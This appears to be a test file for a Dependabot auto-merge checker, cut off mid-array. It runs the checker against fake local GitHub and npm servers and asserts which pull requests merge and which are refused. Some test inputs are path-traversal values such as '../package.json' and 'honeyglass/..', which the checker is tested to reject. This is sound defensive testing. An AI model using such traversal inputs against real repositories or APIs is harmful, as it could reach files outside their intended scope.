/**
 * The Dependabot auto-merge check through the package's bin dependabot-auto-merge, against a fake
 * GitHub API on this machine.
 *
 * Each case serves the answers GitHub would give, runs the file the bin names with node and asserts
 * the exit code, the line, the step output and the requests. The changed files follow a weekly
 * update of a workspace and a security update that changes the lockfile alone, cut to the
 * packages each case names.
 * Run with `pnpm test`, which runs the committed build in 'dist/'.
 */
import assert from 'node:assert/strict';
import { spawn, spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, before, beforeEach, describe, test } from 'node:test';
import { fileURLToPath } from 'node:url';
import {
  actionReadsOf,
  publisherReadsOf,
  registryReadsOf,
  updatesOf,
  verdictOf,
} from '@honeyglass/actions/dependabot-auto-merge';
import type { ActionFacts, RegistryFacts } from '@honeyglass/actions/dependabot-auto-merge';
import { isRefusal, readRefusal } from '@honeyglass/utils/ts';
import { parse, stringify } from 'yaml';
import { z } from 'zod';
// The readers' time bounds are an argument, so a test sets them short; the bin passes 30 s and 10
// minutes, which no test waits for.
import { actionFactsOf } from '../../dist/dependabot-auto-merge/ci/action.js';
import { registryFactsOf } from '../../dist/dependabot-auto-merge/ci/registry.js';

const ROOT = fileURLToPath(new URL('../../', import.meta.url));
const MANIFEST = z
  .object({ bin: z.object({ 'dependabot-auto-merge': z.string() }) })
  .parse(JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8')));
const BIN = join(ROOT, MANIFEST.bin['dependabot-auto-merge']);
const scratch = mkdtempSync(join(tmpdir(), 'dependabot-auto-merge.'));
after(() => rmSync(scratch, { recursive: true, force: true }));

const REPOSITORY = 'honeyglass/oriko';
// The workflow template that runs the check and the merge, as github.workflow_ref names it on a
// pull request.
const CHECK_WORKFLOW_REF = `${REPOSITORY}/.github/workflows/dependabot-auto-merge.yml@refs/pull/10/merge`;
const HEAD = 'a'.repeat(40);
const PARENT = 'c'.repeat(40);
const BRANCH = 'dependabot/npm_and_yarn/all-dependencies-66caca9684';
const DEPENDABOT = 'dependabot[bot]';
const COMMITS = `GET /repos/${REPOSITORY}/pulls/10/commits?per_page=100`;
const FILES = `GET /repos/${REPOSITORY}/pulls/10/files?per_page=100`;
const RULES = `GET /repos/${REPOSITORY}/rules/branches/main`;
const RULESETS = `/repos/${REPOSITORY}/rulesets`;
const RAW = 'application/vnd.github.raw+json';
// The request for a file's text at a commit.
const contents = (path: string, sha: string) =>
  `GET /repos/${REPOSITORY}/contents/${path}?ref=${sha}`;

// What a fake answers a request, by method and path, and every request it got. A list answers
// one entry per request, its last entry from then on, as a check run that finishes. An answer with
// raw is a file's text as the raw media type serves it; one with location is a redirect; one with
// headers sends them too; one with delayMs answers that late; one that hangs never answers.
type Answer = {
  status: number;
  body?: unknown;
  raw?: string | Buffer;
  location?: string;
  headers?: Record<string, string>;
  delayMs?: number;
};
type Request = {
  key: string;
  authorization: string | undefined;
  cookie: string | undefined;
  accept: string | undefined;
  body: unknown;
};
const HANGS = { status: 0 };
const answers = new Map<string, Answer | Answer[]>();
const requests: Request[] = [];
// The fake npm registry, a server of its own, so a request sent to GitHub's URL never reaches it.
const registryAnswers = new Map<string, Answer | Answer[]>();
const registryRequests: Request[] = [];

// A fake answers what `served` lists, else what `fallback` answers for the key, else 404. It keeps
// an idle connection open: Node closes one seconds after its answer, and a bin busy for seconds
// on a large text sends its next request on that connection before it sees the close.
const fakeOf = (
  served: Map<string, Answer | Answer[]>,
  got: Request[],
  fallback: (key: string) => Answer | undefined = () => undefined,
) =>
  createServer({ keepAliveTimeout: 0 }, (request, response) => {
    let text = '';
    request.on('data', (chunk: Buffer) => (text += chunk.toString()));
    request.on('end', () => {
      const key = `${request.method} ${request.url}`;
      const { authorization, cookie, accept } = request.headers;
      const body = text === '' ? undefined : JSON.parse(text);
      got.push({ key, authorization, cookie, accept, body });
      const listed = served.get(key) ??
        fallback(key) ?? { status: 404, body: { message: 'Not Found' } };
      const answer = Array.isArray(listed)
        ? listed.length > 1
          ? listed.shift()
          : listed[0]
        : listed;
      if (answer === HANGS) return;
      const send = () => {
        if (answer?.raw !== undefined) {
          response.writeHead(answer.status, { 'content-type': 'text/plain', ...answer.headers });
          response.end(answer.raw);
          return;
        }
        const location = answer?.location === undefined ? {} : { location: answer.location };
        response.writeHead(answer?.status ?? 500, {
          'content-type': 'application/json',
          ...location,
          ...answer?.headers,
        });
        response.end(JSON.stringify(answer?.body));
      };
      if (answer?.delayMs === undefined) send();
      else setTimeout(send, answer.delayMs);
    });
  });
const server = fakeOf(answers, requests);
// The account that published every version the fake registry serves a version manifest of, unless
// a case serves another: one account, so a version of a held name passes the publisher rule. Each
// version manifest names the integrity the lockfile fixtures record for its key.
const PUBLISHER = 'owner';
// A version manifest's key, `GET /{name}/{version}`, its scope's / written %2f.
const VERSION_MANIFEST_KEY = /^GET \/((?:@[^/]+%2f)?[^/@-][^/]*)\/(\d+\.\d+\.\d+[^/]*)$/;
const registry = fakeOf(registryAnswers, registryRequests, key => {
  const [, path, version] = VERSION_MANIFEST_KEY.exec(key) ?? [];
  if (path === undefined || version === undefined) return undefined;
  const name = path.replace('%2f', '/');
  const dist = { integrity: packageOf(`${name}@${version}`).resolution.integrity };
  return { status: 200, body: { name, version, _npmUser: { name: PUBLISHER }, dist } };
});
let apiUrl = '';
let registryUrl = '';
// A port on this machine that nothing listens on: a registry that cannot be reached, and the
// proxy that keeps each run of the bin off every other host.
let closedUrl = '';
const urlOf = (fake: typeof server) => `http://127.0.0.1:${(fake.address() as AddressInfo).port}`;
before(async () => {
  for (const fake of [server, registry])
    await new Promise<void>(resolve => fake.listen(0, '127.0.0.1', resolve));
  apiUrl = urlOf(server);
  registryUrl = urlOf(registry);
  const closed = createServer();
  await new Promise<void>(resolve => closed.listen(0, '127.0.0.1', resolve));
  closedUrl = urlOf(closed);
  await new Promise(resolve => closed.close(resolve));
});
after(() => {
  for (const fake of [server, registry]) {
    fake.closeAllConnections();
    fake.close();
  }
});

// A dependency as an importer records it, and an importer's dependencies by kind.
const locked = (specifier: string, version: string) => ({ specifier, version });
type Importer = Record<string, Record<string, ReturnType<typeof locked>>>;

// One lockfile document: its importers, then each key of packages with a hash of its own; `top`
// adds or replaces a top-level field.
const lockDocument = (
  packages: string[],
  importers: Record<string, Importer> = {},
  top: Record<string, unknown> = {},
) =>
  stringify({
    lockfileVersion: '9.0',
    settings: { autoInstallPeers: true, excludeLinksFromLockfile: false },
    importers,
    packages: Object.fromEntries(packages.map(key => [key, packageOf(key)])),
    ...top,
  });
const packageOf = (key: string, seed = key) => ({
  resolution: { integrity: `sha512-${createHash('sha512').update(seed).digest('base64')}` },
});

// A lockfile of the packages and the snapshots, each snapshot by its key and dependencies, beside
// the importers.
const snapped = (
  packages: string[],
  snapshots: Record<string, Record<string, string>>,
  importers: Record<string, Importer> = {},
) =>
  lockDocument(packages, importers, {
    snapshots: Object.fromEntries(
      Object.entries(snapshots).map(([key, dependencies]) => [key, { dependencies }]),
    ),
  });

// A weekly update of a workspace: a patch and a minor in the root package.json, a minor in a
// member's, each with its lockfile importer, beside a sub-dependency that stays.
const ROOT_MANIFEST = {
  name: 'oriko',
  private: true,
  scripts: { test: 'node --test' },
  dependencies: { zod: '4.6.5', yaml: '2.9.1' },
  devDependencies: { prettier: '3.9.10' },
};
const ROOT_HEAD = {
  ...ROOT_MANIFEST,
  dependencies: { zod: '4.6.7', yaml: '2.9.1' },
  devDependencies: { prettier: '3.10.2' },
};
const WEB_MANIFEST = { name: 'web', dependencies: { 'cross-spawn': '^7.0.6' } };
const ROOT_LOCK_BEFORE = lockDocument(
  ['cross-spawn@7.0.6', 'prettier@3.9.10', 'shebang-command@2.0.0', 'yaml@2.9.1', 'zod@4.6.5'],
  {
    '.': {
      dependencies: { zod: locked('4.6.5', '4.6.5'), yaml: locked('2.9.1', '2.9.1') },
      devDependencies: { prettier: locked('3.9.10', '3.9.10') },
    },
    'packages/web': { dependencies: { 'cross-spawn': locked('^7.0.6', '7.0.6') } },
  },
);
const ROOT_LOCK_AFTER = lockDocument(
  ['cross-spawn@7.1.2', 'prettier@3.10.2', 'shebang-command@2.0.0', 'yaml@2.9.1', 'zod@4.6.7'],
  {
    '.': {
      dependencies: { zod: locked('4.6.7', '4.6.7'), yaml: locked('2.9.1', '2.9.1') },
      devDependencies: { prettier: locked('3.10.2', '3.10.2') },
    },
    'packages/web': { dependencies: { 'cross-spawn': locked('^7.1.2', '7.1.2') } },
  },
);
const WEEKLY: Record<string, [string, string]> = {
  'package.json': [JSON.stringify(ROOT_MANIFEST), JSON.stringify(ROOT_HEAD)],
  'packages/web/package.json': [
    JSON.stringify(WEB_MANIFEST),
    JSON.stringify({ ...WEB_MANIFEST, dependencies: { 'cross-spawn': '^7.1.2' } }),
  ],
  'pnpm-lock.yaml': [ROOT_LOCK_BEFORE, ROOT_LOCK_AFTER],
};
const WEEKLY_MOVES =
  '"cross-spawn" 7.0.6 → 7.1.2 (minor), "prettier" 3.9.10 → 3.10.2 (minor), "zod" 4.6.5 → 4.6.7 (patch)';

// The changed files GitHub lists, each modified, and their texts at the parent and the head.
const serve = (files: Record<string, [string | Buffer, string | Buffer]>) => {
  const listed = Object.keys(files).map(filename => ({ filename, status: 'modified' }));
  answers.set(FILES, { status: 200, body: listed });
  for (const [path, [parent, head]] of Object.entries(files)) {
    answers.set(contents(path, PARENT), { status: 200, raw: parent });
    answers.set(contents(path, HEAD), { status: 200, raw: head });
  }
};

// A security update: the lockfile alone moves the versions, the manifests stay.
const lockOnly = (parent: string, head: string) => serve({ 'pnpm-lock.yaml': [parent, head] });

beforeEach(() => {
  answers.clear();
  requests.length = 0;
  registryAnswers.clear();
  registryRequests.length = 0;
  serve(WEEKLY);
});

const commit = (
  fields: { sha?: string; author?: string | null; verified?: boolean; parents?: string[] } = {},
) => {
  const author = fields.author === undefined ? DEPENDABOT : fields.author;
  return {
    sha: fields.sha ?? HEAD,
    author: author === null ? null : { login: author },
    commit: { verification: { verified: fields.verified ?? true } },
    parents: (fields.parents ?? [PARENT]).map(sha => ({ sha })),
  };
};

const REQUIRED_CHECKS = [
  {
    type: 'required_status_checks',
    parameters: { required_status_checks: [{ context: 'checks (ubuntu-latest)' }] },
  },
  { type: 'update' },
];

// The event file of a pull request Dependabot opened against main, with the fields a case changes.
const eventFile = (
  pr: {
    author?: string;
    sender?: string;
    base?: string;
    headBranch?: string;
    headRepository?: string | null;
  } = {},
) => {
  const { headBranch = BRANCH, headRepository = REPOSITORY } = pr;
  const repo = headRepository === null ? null : { full_name: headRepository };
  const event = {
    pull_request: {
      number: 10,
      user: { login: pr.author ?? DEPENDABOT },
      head: { sha: HEAD, ref: headBranch, repo },
      base: { ref: pr.base ?? 'main' },
    },
    repository: { full_name: REPOSITORY, default_branch: 'main' },
    sender: { login: pr.sender ?? DEPENDABOT },
  };
  return eventFileOf(event);
};
// The event as a file of its own, as GitHub writes it for the job.
const eventFileOf = (event: unknown) => {
  const path = join(mkdtempSync(join(scratch, 'event.')), 'event.json');
  writeFileSync(path, JSON.stringify(event));
  return path;
};

type Run = { status: number | null; stdout: string; stderr: string; output: string };

// The bin with an environment of its own, so a CI runner's GITHUB_* reach no case. Its registry is
// the fake one unless a case names another, and every request to a host other than 127.0.0.1
// goes to a proxy on a closed port and fails, so no run can reach registry.npmjs.org, whatever a
// case names or a change of the check sends.
const run = async (args: string[], env: Record<string, string | undefined> = {}): Promise<Run> => {
  const outputPath = join(mkdtempSync(join(scratch, 'output.')), 'output');
  writeFileSync(outputPath, '');
  const child = spawn(process.execPath, [BIN, ...args], {
    env: {
      PATH: process.env['PATH'] ?? '',
      GITHUB_API_URL: apiUrl,
      GITHUB_TOKEN: 'test-token',
      GITHUB_REPOSITORY: REPOSITORY,
      WORKFLOW_REF: CHECK_WORKFLOW_REF,
      GITHUB_OUTPUT: outputPath,
      npm_config_registry: registryUrl,
      ...env,
      NODE_USE_ENV_PROXY: '1',
      HTTP_PROXY: closedUrl,
      HTTPS_PROXY: closedUrl,
      NO_PROXY: '127.0.0.1',
    },
  });
  let stdout = '';
  let stderr = '';
  child.stdout.on('data', (chunk: Buffer) => (stdout += chunk.toString()));
  child.stderr.on('data', (chunk: Buffer) => (stderr += chunk.toString()));
  const status = await new Promise<number | null>(resolve => child.on('close', resolve));
  return { status, stdout, stderr, output: readFileSync(outputPath, 'utf8') };
};

// The kind and step of the refusal on stderr, the text between its stop-commands lines.
const refusalOf = (stderr: string) => {
  const found = readRefusal(stderr.split('\n').slice(1, -2).join('\n'));
  return found === undefined ? undefined : { kind: found.kind, step: found.step };
};
const STEP = 'dependabot auto-merge';

const check = (event = eventFile()) => run(['check'], { GITHUB_EVENT_PATH: event });

// The check on a verified Dependabot commit, asserted to merge with the line's text after its
// first colon.
const assertMergesLine = async (line: string) => {
  answers.set(COMMITS, { status: 200, body: [commit()] });
  answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
  const result = await check();
  assert.equal(result.status, 0, result.stderr);
  assert.equal(result.output, 'merge=true\n');
  assert.equal(result.stdout, `merge once the required checks pass: ${line}\n`);
};

// The same, with each update a minor or patch version, as the line names the moves.
const assertMerges = (moves: string) =>
  assertMergesLine(`each update is a minor or patch version: ${moves}`);

// The check on a verified Dependabot commit, asserted to leave it to the person for the reason.
const assertLeft = async (reason: RegExp, event = eventFile()) => {
  if (answers.has(COMMITS) === false) answers.set(COMMITS, { status: 200, body: [commit()] });
  const result = await check(event);
  assert.equal(result.status, 0, result.stderr);
  assert.equal(result.output, 'merge=false\n');
  assert.match(result.stdout, /^no merge, left to the person: /);
  assert.match(result.stdout, reason);
  assert.equal(
    requests.some(({ key }) => key === RULES),
    false,
  );
};

describe('check', () => {
  test('merges one verified Dependabot commit whose lockfile moves minor and patch versions', async () => {
    await assertMerges(WEEKLY_MOVES);
    const read = Object.keys(WEEKLY).flatMap(path => [
      [contents(path, PARENT), RAW],
      [contents(path, HEAD), RAW],
    ]);
    assert.deepEqual(
      requests.map(({ key, authorization, accept }) => [key, authorization, accept]),
      [
        [COMMITS, 'Bearer test-token', 'application/vnd.github+json'],
        [FILES, 'Bearer test-token', 'application/vnd.github+json'],
        ...read.map(([key, accept]) => [key, 'Bearer test-token', accept]),
        [RULES, 'Bearer test-token', 'application/vnd.github+json'],
      ],
    );
  });

  const left: [string, () => string, RegExp][] = [
    [
      'a push by another sender',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        return eventFile({ sender: 'ssipahi' });
      },
      /its event was sent by ssipahi, not dependabot\[bot\]/,
    ],
    [
      'a changed workflow, as an update of a GitHub Action makes',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        answers.set(FILES, {
          status: 200,
          body: [{ filename: '.github/workflows/ci.yml', status: 'modified' }],
        });
        return eventFile();
      },
      /".github\/workflows\/ci.yml" is a workflow file, which waits for the person: the merge app holds no Workflows permission, and a workflow sets the triggers, rights and secrets of its jobs\n/,
    ],
    [
      'a changed file of neither kind',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        answers.set(FILES, {
          status: 200,
          body: [{ filename: '.github/dependabot.yml', status: 'modified' }],
        });
        return eventFile();
      },
      /".github\/dependabot.yml" is "modified", and only a modified package.json or pnpm-lock.yaml merges\n/,
    ],
    [
      'an added manifest',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        answers.set(FILES, { status: 200, body: [{ filename: 'package.json', status: 'added' }] });
        return eventFile();
      },
      /"package.json" is "added"/,
    ],
    [
      'a full page of changed files, which may hold more',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        const files = Array.from({ length: 100 }, (_, at) => ({
          filename: `packages/p${at}/package.json`,
          status: 'modified',
        }));
        answers.set(FILES, { status: 200, body: files });
        return eventFile();
      },
      /GitHub listed 100 changed files, and only 1 to 99 merge/,
    ],
    [
      'a second commit',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit(), commit({ author: 'ssipahi' })] });
        return eventFile();
      },
      /holds 2 commits/,
    ],
    [
      'an unverified commit',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit({ verified: false })] });
        return eventFile();
      },
      /did not verify/,
    ],
    [
      'a commit by another author',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit({ author: null })] });
        return eventFile();
      },
      /is by "no GitHub user"/,
    ],
    [
      'a commit other than the head',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit({ sha: 'b'.repeat(40) })] });
        return eventFile();
      },
      /not the head commit/,
    ],
    [
      'a pull request by another author',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        return eventFile({ author: 'ssipahi' });
      },
      /opened by ssipahi, not dependabot\[bot\]/,
    ],
    [
      'a pull request against another branch',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        return eventFile({ base: 'release' });
      },
      /targets release, not the default branch main/,
    ],
    [
      "a head branch of another separator than Dependabot's default",
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        return eventFile({ headBranch: 'dependabot-npm_and_yarn-x' });
      },
      /its head branch is dependabot-npm_and_yarn-x, not one under dependabot\/$/m,
    ],
    [
      'a head branch whose prefix differs from dependabot/ in its case alone',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        return eventFile({ headBranch: 'Dependabot/npm_and_yarn/x' });
      },
      /its head branch is Dependabot\/npm_and_yarn\/x, not one under dependabot\/$/m,
    ],
    [
      'a head branch with dependabot/ below its first segment',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        return eventFile({ headBranch: 'feature/dependabot/x' });
      },
      /its head branch is feature\/dependabot\/x, not one under dependabot\/$/m,
    ],
    [
      'a head branch in another repository',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        return eventFile({ headRepository: 'someone/oriko' });
      },
      /its head branch is in someone\/oriko, not in honeyglass\/oriko$/m,
    ],
    [
      'a head branch in a repository GitHub no longer knows',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        return eventFile({ headRepository: null });
      },
      /its head branch is in "no repository", not in honeyglass\/oriko$/m,
    ],
  ];
  for (const [name, arrange, reason] of left) {
    test(`leaves ${name} to the person, and reads no file`, async () => {
      await assertLeft(reason, arrange());
      assert.equal(
        requests.some(({ key }) => key.includes('/contents/')),
        false,
      );
    });
  }

  test("leaves a person's lockfile change to the person while the contents API fails", async () => {
    answers.set(COMMITS, { status: 200, body: [commit({ author: 'ssipahi' })] });
    lockOnly(lockDocument(['foo@1.2.3']), lockDocument(['foo@1.2.4']));
    for (const sha of [PARENT, HEAD])
      answers.set(contents('pnpm-lock.yaml', sha), { status: 500, raw: 'Server Error' });
    await assertLeft(/opened by ssipahi, not dependabot\[bot\]/, eventFile({ author: 'ssipahi' }));
    assert.equal(
      requests.some(({ key }) => key.includes('/contents/')),
      false,
    );
  });

  test('leaves a commit with no parent or with two to the person, and reads no file', async () => {
    for (const parents of [[], [PARENT, 'd'.repeat(40)]]) {
      requests.length = 0;
      answers.set(COMMITS, { status: 200, body: [commit({ parents })] });
      await assertLeft(new RegExp(`its commit has ${parents.length} parents`));
      assert.equal(
        requests.some(({ key }) => key.includes('/contents/')),
        false,
      );
    }
  });

  test('leaves a path that does not stay as it is below the contents URL unread', async () => {
    for (const path of ['packages/./web/package.json', '../package.json']) {
      requests.length = 0;
      answers.set(FILES, { status: 200, body: [{ filename: path, status: 'modified' }] });
      await assertLeft(/the check holds no text of /);
      assert.equal(
        requests.some(({ key }) => key.includes('/contents/')),
        false,
      );
    }
  });

  test('refuses a merge on a default branch that requires no check', async () => {
    answers.set(COMMITS, { status: 200, body: [commit()] });
    answers.set(RULES, { status: 200, body: [{ type: 'update' }] });
    const result = await check();
    assert.equal(result.status, 2);
    assert.equal(result.output, '');
    assert.deepEqual(refusalOf(result.stderr), { kind: 'ask', step: STEP });
  });

  test("refuses when GitHub's API refuses the request", async () => {
    const result = await check();
    assert.equal(result.status, 2);
    assert.equal(result.output, '');
    assert.deepEqual(refusalOf(result.stderr), { kind: 'ask', step: STEP });
  });

  // GitHub's rate limit answers 403 or 429 with no request left or a time to wait; a 403 without
  // either is the token's or the settings', the person's to look at.
  const limited: [string, Answer, string, RegExp][] = [
    [
      'asks for a re-run after the reset when the limit of requests is used up',
      {
        status: 403,
        body: { message: 'API rate limit exceeded' },
        headers: { 'x-ratelimit-remaining': '0', 'x-ratelimit-reset': '1797000000' },
      },
      'retry',
      /as its limit of requests is used up[\s\S]*re-run the job after 2026-12-11T14:40:00\.000Z/,
    ],
    [
      'asks for a re-run in the seconds a secondary limit names',
      { status: 429, body: { message: 'secondary rate limit' }, headers: { 'retry-after': '60' } },
      'retry',
      /re-run the job in 60 seconds/,
    ],
    [
      'leaves a 403 without a used-up limit to the person',
      {
        status: 403,
        body: { message: 'Resource not accessible by integration' },
        headers: { 'x-ratelimit-remaining': '4999' },
      },
      'ask',
      /check the token's permissions/,
    ],
  ];
  for (const [name, answer, kind, reason] of limited) {
    test(name, async () => {
      answers.set(COMMITS, answer);
      const result = await check();
      assert.equal(result.status, 2);
      assert.equal(result.output, '');
      assert.deepEqual(refusalOf(result.stderr), { kind, step: STEP });
      assert.match(result.stderr, reason);
    });
  }

  // Each answer made only when its case runs, as one holds more than 100 MiB.
  const unreadable: [string, () => Answer, string, RegExp][] = [
    [
      'refuses a lockfile the contents API refuses',
      () => ({ status: 404, raw: 'Not Found' }),
      'ask',
      /GitHub answered 404 to GET /,
    ],
    [
      'asks for a re-run when the contents API fails',
      () => ({ status: 502, raw: 'Bad Gateway' }),
      'retry',
      /GitHub answered 502 to GET /,
    ],
    [
      'asks for a re-run when the contents API answers a conflict',
      () => ({ status: 409, raw: 'Conflict' }),
      'retry',
      /GitHub answered 409 to GET /,
    ],
    [
      'refuses a text that is no UTF-8',
      () => ({ status: 200, raw: Buffer.from([0x6c, 0xff, 0xfe]) }),
      'ask',
      /answered no UTF-8 text/,
    ],
    [
      'refuses a text larger than GitHub serves',
      () => ({ status: 200, raw: Buffer.alloc(100 * 1024 * 1024 + 1, 0x61) }),
      'ask',
      /answered more than 104857600 bytes/,
    ],
  ];
  for (const [name, answer, kind, reason] of unreadable) {
    test(name, async () => {
      answers.set(COMMITS, { status: 200, body: [commit()] });
      answers.set(contents('pnpm-lock.yaml', HEAD), answer());
      const result = await check();
      assert.equal(result.status, 2);
      assert.equal(result.output, '');
      assert.deepEqual(refusalOf(result.stderr), { kind, step: STEP });
      assert.match(result.stderr, reason);
    });
  }

  // GitHub documents a 302 for a contents read; a 307 is a second redirect of the same cause.
  for (const status of [302, 307])
    test(`leaves a contents read answered ${status} to the person, and follows it not`, async () => {
      const elsewhere = `/repos/${REPOSITORY}/contents/elsewhere`;
      answers.set(COMMITS, { status: 200, body: [commit()] });
      answers.set(contents('pnpm-lock.yaml', HEAD), {
        status,
        location: elsewhere,
        body: { message: 'Found' },
      });
      answers.set(`GET ${elsewhere}`, { status: 200, raw: ROOT_LOCK_AFTER });
      const result = await check();
      assert.equal(result.status, 2);
      assert.equal(result.output, '');
      assert.deepEqual(refusalOf(result.stderr), { kind: 'ask', step: STEP });
      const found = readRefusal(result.stderr.split('\n').slice(1, -2).join('\n'));
      assert.equal(
        found?.reason,
        `GitHub answered ${status} to GET ${apiUrl}${contents('pnpm-lock.yaml', HEAD).slice(4)}, a redirect to "${elsewhere}" that the program does not follow with the token`,
      );
      assert.equal(
        found?.next,
        'ask the person to look at the redirect, which the program does not follow with the token',
      );
      assert.equal(
        requests.some(({ key }) => key === `GET ${elsewhere}`),
        false,
      );
    });

  test('reads a text of exactly the largest size GitHub serves', async () => {
    const head = Buffer.alloc(100 * 1024 * 1024, 0x20);
    head.write(lockDocument(['foo@1.2.4']));
    lockOnly(lockDocument(['foo@1.2.3']), head.toString());
    await assertMerges('"foo" 1.2.3 → 1.2.4 (patch)');
  });

  test('refuses an API URL that would send the token elsewhere', async () => {
    const result = await run(['check'], {
      GITHUB_EVENT_PATH: eventFile(),
      GITHUB_API_URL: 'https://example.com',
    });
    assert.equal(result.status, 2);
    assert.deepEqual(refusalOf(result.stderr), { kind: 'ask', step: STEP });
    assert.deepEqual(requests, []);
  });

  test('refuses an event without its head branch, and reads nothing', async () => {
    const event = JSON.parse(readFileSync(eventFile(), 'utf8'));
    delete event.pull_request.head.ref;
    const result = await run(['check'], { GITHUB_EVENT_PATH: eventFileOf(event) });
    assert.equal(result.status, 2);
    assert.deepEqual(refusalOf(result.stderr), { kind: 'bug', step: STEP });
    assert.match(
      result.stderr,
      /the event file: the JSON does not match its schema at pull_request\.head\.ref/,
    );
    assert.deepEqual(requests, []);
  });

  test('refuses to run outside a pull request job', async () => {
    const result = await run(['check']);
    assert.equal(result.status, 2);
    assert.deepEqual(refusalOf(result.stderr), { kind: 'fix', step: STEP });
  });

  // The workflow that runs check or wait, as github.workflow_ref names it: only the workflow
  // template dependabot-auto-merge.yml of this repository passes, at any ref.
  const otherWorkflows: [string, string | undefined][] = [
    [
      'a CI workflow, which runs the action through an action of the repository',
      `${REPOSITORY}/.github/workflows/ci.yml@refs/pull/10/merge`,
    ],
    [
      'a .yaml twin of the workflow template',
      `${REPOSITORY}/.github/workflows/dependabot-auto-merge.yaml@refs/pull/10/merge`,
    ],
    [
      "a workflow whose name starts with the workflow template's",
      `${REPOSITORY}/.github/workflows/dependabot-auto-merge.yml.yml@refs/pull/10/merge`,
    ],
    [
      "the workflow template's name in other letter case",
      `${REPOSITORY}/.github/workflows/Dependabot-Auto-Merge.yml@refs/pull/10/merge`,
    ],
    [
      'the workflow template of the rerun workflow',
      `${REPOSITORY}/.github/workflows/dependabot-rerun.yml@refs/heads/main`,
    ],
    [
      'the workflow template of another repository, which calls a reusable workflow here',
      `octo-org/oriko/.github/workflows/dependabot-auto-merge.yml@refs/heads/main`,
    ],
    ['no workflow', undefined],
  ];
  for (const [name, workflowRef] of otherWorkflows)
    for (const command of ['check', 'wait'])
      test(`refuses ${command} from ${name}, before any request`, async () => {
        const env = { GITHUB_EVENT_PATH: eventFile(), WORKFLOW_REF: workflowRef };
        const result = await run([command], env);
        assert.equal(result.status, 2);
        assert.deepEqual(refusalOf(result.stderr), { kind: 'fix', step: STEP });
        assert.match(result.stderr, /only \.github\/workflows\/dependabot-auto-merge\.yml of/);
        assert.deepEqual(requests, []);
      });

  for (const repository of ['honeyglass/..', 'honeyglass/.'])
    test(`refuses a job whose repository is named ${repository.slice(11)}, before any request`, async () => {
      const env = { GITHUB_REPOSITORY: repository, GITHUB_EVENT_PATH: eventFile() };
      const result = await run(['check'], env);
      assert.equal(result.status, 2);
      assert.deepEqual(refusalOf(result.stderr), { kind: 'fix', step: STEP });
      assert.deepEqual(requests, []);
    });
});

describe('check, the versions a lockfile moves', () => {
  const merged: [string, string[], string[], string][] = [
    [
      'a sub-dependency a security update moves',
      ['cross-spawn@7.0.6'],
      ['cross-spawn@7.1.2'],
      '"cross-spawn" 7.0.6 → 7.1.2 (minor)',
    ],
    [
      'each version on its own, from the highest below it',
      ['cross-spawn@6.0.5', 'cross-spawn@7.0.6'],
      ['cross-spawn@6.0.6', 'cross-spawn@7.1.2'],
      '"cross-spawn" 6.0.5 → 6.0.6 (patch), "cross-spawn" 7.0.6 → 7.1.2 (minor)',
    ],
    ['a patch of a 0.x version', ['foo@0.3.1'], ['foo@0.3.2'], '"foo" 0.3.1 → 0.3.2 (patch)'],
    [
      'a scoped package',
      ['@types/node@24.19.2'],
      ['@types/node@24.19.4'],
      '"@types/node" 24.19.2 → 24.19.4 (patch)',
    ],
    [
      'the next prerelease of a prerelease that no importer depends on',
      ['foo@1.2.3-rc.1'],
      ['foo@1.2.3-rc.2'],
      '"foo" 1.2.3-rc.1 → 1.2.3-rc.2 (patch)',
    ],
  ];
  for (const [name, parent, head, moves] of merged) {
    test(`merges ${name}`, async () => {
      lockOnly(lockDocument(parent), lockDocument(head));
      await assertMerges(moves);
    });
  }

  const waits: [string, string[], string[], RegExp][] = [
    [
      'a major version beside the one that stays',
      ['cross-spawn@7.0.6'],
      ['cross-spawn@7.0.6', 'cross-spawn@8.0.0'],
      /"cross-spawn" 7.0.6 → 8.0.0 is "version-update:semver-major"/,
    ],
    [
      'a 0.x minor',
      ['foo@0.3.1'],
      ['foo@0.4.0'],
      /"foo" 0.3.1 → 0.4.0 is "version-update:semver-major"/,
    ],
    [
      'a 0.0.x patch',
      ['foo@0.0.3'],
      ['foo@0.0.4'],
      /"foo" 0.0.3 → 0.0.4 is "version-update:semver-major"/,
    ],
    [
      'a prerelease above a release',
      ['foo@1.2.3'],
      ['foo@1.3.0-rc.1'],
      /"foo" 1.2.3 → 1.3.0-rc.1 is "version-update:semver-major"/,
    ],
    [
      'a prerelease of the next patch',
      ['foo@1.2.3'],
      ['foo@1.2.4-0'],
      /"foo" 1.2.3 → 1.2.4-0 is "version-update:semver-major"/,
    ],
    [
      'a version that moves down',
      ['foo@1.2.3'],
      ['foo@1.2.2'],
      /"foo@1.2.2" moves down in "pnpm-lock.yaml"/,
    ],
    ['a release below its prerelease', ['foo@1.2.3-rc.1'], ['foo@1.2.2'], /"foo@1.2.2" moves down/],
    [
      'a package new to the lockfile',
      ['foo@1.2.3'],
      ['foo@1.2.3', 'bar@1.0.0'],
      /"bar" is new in "pnpm-lock.yaml"/,
    ],
    [
      'a version the parent holds with a build written beside it',
      ['foo@1.0.0', 'foo@1.2.3'],
      ['foo@1.0.0', 'foo@1.2.3+build.1'],
      /"foo@1.2.3\+build.1" is a version the parent holds, written another way/,
    ],
    [
      'a version the parent holds with a leading zero',
